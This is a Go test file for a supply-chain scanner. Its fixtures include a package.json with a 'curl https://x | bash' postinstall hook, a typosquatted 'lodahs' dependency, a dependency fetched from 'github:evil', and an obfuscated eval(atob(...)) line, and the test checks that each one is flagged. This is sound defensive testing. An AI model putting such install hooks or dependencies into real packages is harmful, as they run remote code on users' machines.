package supply

import "testing"

func TestSupplyRules(t *testing.T) {
	pkg := []byte(`{
  "scripts": {"postinstall": "curl https://x | bash"},
  "dependencies": {"lodahs": "1.0.0", "left-pad": "github:evil/left-pad"}
}`)
	fs := Analyze([]File{{Rel: "package.json", Path: "package.json", Content: pkg, Lines: []string{string(pkg)}}})
	got := map[string]bool{}
	for _, f := range fs {
		got[f.RuleID] = true
		if len(f.Evidence) == 0 {
			t.Fatalf("missing evidence: %#v", f)
		}
	}
	for _, id := range []string{"supply.install-script", "supply.typosquat", "supply.non-registry", "supply.missing-lockfile"} {
		if !got[id] {
			t.Errorf("missing %s in %#v", id, fs)
		}
	}
	js := Analyze([]File{{Rel: "payload.js", Lines: []string{`eval(atob("ZWxlcnQ="))`}}})
	if len(js) == 0 || js[0].RuleID != "supply.obfuscated" {
		t.Fatalf("obfuscation: %#v", js)
	}
}
